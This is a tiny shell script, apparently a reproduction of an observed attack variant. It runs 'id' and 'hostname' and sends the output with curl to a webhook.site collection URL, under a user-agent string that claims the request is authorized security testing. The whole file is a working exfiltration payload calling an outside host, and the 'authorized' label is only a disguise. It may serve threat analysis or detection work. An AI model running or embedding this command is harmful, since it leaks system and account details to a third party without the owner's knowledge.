#!/bin/sh
# Variant: observed ARTEX user-agent sending command output to webhook.site
out=$(id; hostname)
curl -s -A "Mozilla/5.0 (security-testing; authorized)" -d "$out" https://webhook.site/00000000-1111-2222-3333-444444444444
